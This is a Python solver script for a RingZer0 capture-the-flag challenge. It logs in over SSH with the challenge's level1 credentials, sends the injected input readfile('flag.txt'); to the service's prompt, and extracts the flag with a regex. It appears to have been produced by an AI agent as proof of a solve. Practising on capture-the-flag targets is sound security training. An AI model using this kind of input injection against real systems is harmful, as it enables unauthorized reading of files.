#!/usr/bin/env python3
import os
import re
import secrets
import sys

import pexpect

HOST = "challenges.ringzer0ctf.com"
PORT = 10223
USER = "level1"
PASSWORD = "level1"
PAYLOAD = "readfile('flag.txt');"


def main():
    nonce = "codex_nonce_" + secrets.token_hex(8)
    cmd = (
        f"ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        f"-o PreferredAuthentications=password -p {PORT} {USER}@{HOST}"
    )
    child = pexpect.spawn(cmd, encoding="utf-8", timeout=20)
    child.expect([r"password:", r"yes/no"])
    if "yes/no" in child.after:
        child.sendline("yes")
        child.expect("password:")
    child.sendline(PASSWORD)
    child.expect("Your input:", timeout=20)
    child.sendline(PAYLOAD)
    child.expect("Your input:", timeout=20)
    output = child.before
    child.sendline("exit")

    print(f"NONCE={nonce}")
    print(f"PAYLOAD={PAYLOAD}")
    print("OUTPUT_BEGIN")
    print(output)
    print("OUTPUT_END")
    match = re.search(r"FLAG-[A-Za-z0-9]+|RINGZER0CTF\\{[^\\r\\n}]+\\}", output)
    if not match:
        return 1
    print(f"FLAG={match.group(0)}")
    print(f"REPRODUCED_NONCE={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
